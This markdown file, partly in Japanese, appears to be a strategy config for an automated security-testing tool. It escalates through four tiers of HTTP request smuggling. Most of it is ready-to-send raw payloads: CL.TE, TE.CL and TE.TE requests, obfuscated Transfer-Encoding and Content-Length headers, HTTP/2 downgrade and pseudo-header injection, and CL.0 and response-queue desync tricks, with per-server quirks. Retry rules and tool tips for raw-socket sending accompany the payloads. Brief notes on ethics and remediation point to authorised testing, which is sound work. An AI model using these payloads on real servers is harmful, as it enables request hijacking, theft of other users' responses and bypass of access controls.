---
type: http_smuggling
max_iterations: 4
---

# HTTP Request Smuggling Refinement Strategy

## Tier 1: Canonical CL.TE / TE.CL / TE.TE

```
# CL.TE (front uses CL, back uses TE)
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

GSMUG / HTTP/1.1
X:

# TE.CL (front uses TE, back uses CL)
POST / HTTP/1.1
Host: target.com
Content-Length: 4
Transfer-Encoding: chunked

12
GSMUG / HTTP/1.1
Host: target.com
Content-Length: 200

x=
0


# TE.TE — TE header obfuscation so back-end ignores TE
Transfer-Encoding: chunked
Transfer-Encoding: x

Transfer-Encoding : chunked
Transfer-Encoding: chunked, identity
Transfer-Encoding:  chunked
Transfer-Encoding:chunked  (vertical tab)
```

**成功条件**: oracle signal-a (timing) or signal-b (next request status anomaly)。
**次 tier トリガー**: 全 variant で 400 / no anomaly。

## Tier 2: Header Obfuscation

```
# Whitespace / case
Transfer-encoding: chunked
TRANSFER-ENCODING: chunked
Transfer-Encoding\t: chunked
\tTransfer-Encoding: chunked
Transfer-Encoding\x0c: chunked

# Duplicate CL with conflicting values
Content-Length: 6
Content-Length: 5

# CL with line folding (RFC obsolete)
Content-Length:
 6

# Header smuggling via newline
X-Foo: bar\r\nContent-Length: 10
```

**成功条件**: obfuscated header で desync。
**次 tier トリガー**: front/back 両方 strict parser。

## Tier 3: HTTP/2 Specific (H2.CL / H2.TE / Pseudo-header)

```
# H2.CL — back-end downgrades H2 → H1.1, attacker injects content-length
:method = POST
:path = /
:authority = target.com
content-length = 0    (claim no body in H2)

[binary frame body of arbitrary size]

# H2.TE — TE in H2 (forbidden by spec but back-end may accept)
transfer-encoding = chunked

# Pseudo-header injection
:method = GET / HTTP/1.1\r\nHost: evil
:authority = target.com\r\nX: 1

# Request line smuggle through h2c upgrade
GET / HTTP/1.1
Connection: Upgrade, HTTP2-Settings
Upgrade: h2c
HTTP2-Settings: AAMAAABkAAQAAP__
```

**成功条件**: HTTP/2 経由で desync (smuggler.py / Burp HTTP Request Smuggler の H2 mode)。
**次 tier トリガー**: H2 endpoint なし or 上記全 reject。

## Tier 4: Side-channel / CL.0 / Connection-state / Response Queue

```
# CL.0 (back-end ignores body entirely)
POST /api/v2/x HTTP/1.1
Content-Length: 50

GET /admin HTTP/1.1
Host: target.com


# Hop-by-hop header strip on intermediary
Connection: close, X-Forwarded-For
X-Forwarded-For: 127.0.0.1

# Connection-state pollution
- 1st request normal, 2nd has Content-Length: 0 + body
- back-end keep-alive corruption

# Response queue desync
- attacker 自身のリクエストの response が次の victim の response と入れ替わる
- 観測: 自分が送った GET /a に対するレスポンスが /b のもの

# Server-specific quirks
- Apache: `Content-Length: 6\nTransfer-Encoding: chunked`
- nginx: `\r\nContent-Length:` lowercase tab
- Cloudflare: `0`-only chunk after body
- AWS ALB: known TE.0 path
```

**成功条件**: CL.0 で smuggle confirmed or response queue desync 確認。
**尽きたら**: refuted_with_all_tiers。

## Tier Priority Rules

- **cl_and_te_rejected (r1)** → Tier 2 (header obfuscation)
- **te_chunked_normalized (r2)** → Tier 3 (HTTP/2)
- **http2_only_endpoint (r3)** → Tier 3 (H2.CL/H2.TE) を直接
- **timing_unstable (i1)** → 中央値 / Connection: close で再現性向上
- **cdn_normalizes (i2)** → origin 直叩き or 別 path で normalization の隙
- **h2_downgrade_path (i3)** → Tier 3 H2 直接

## メモ

- 必ず raw socket / `socket.sendall` で送信 — requests/curl は header を整形して desync しない
- production 影響: smuggle は必ず victim を要する → 自分の別 session を victim 役にする
- timing-based detection (signal-a) を優先、victim capture は強い証拠だが倫理的責任
- 修復: front/back を同一 HTTP parser に統一、CL+TE 同時の reject、HTTP/2 native (downgrade なし)
- Tools: smuggler.py, http2smugl, Burp HTTP Request Smuggler extension, nuclei `http-smuggling-*`
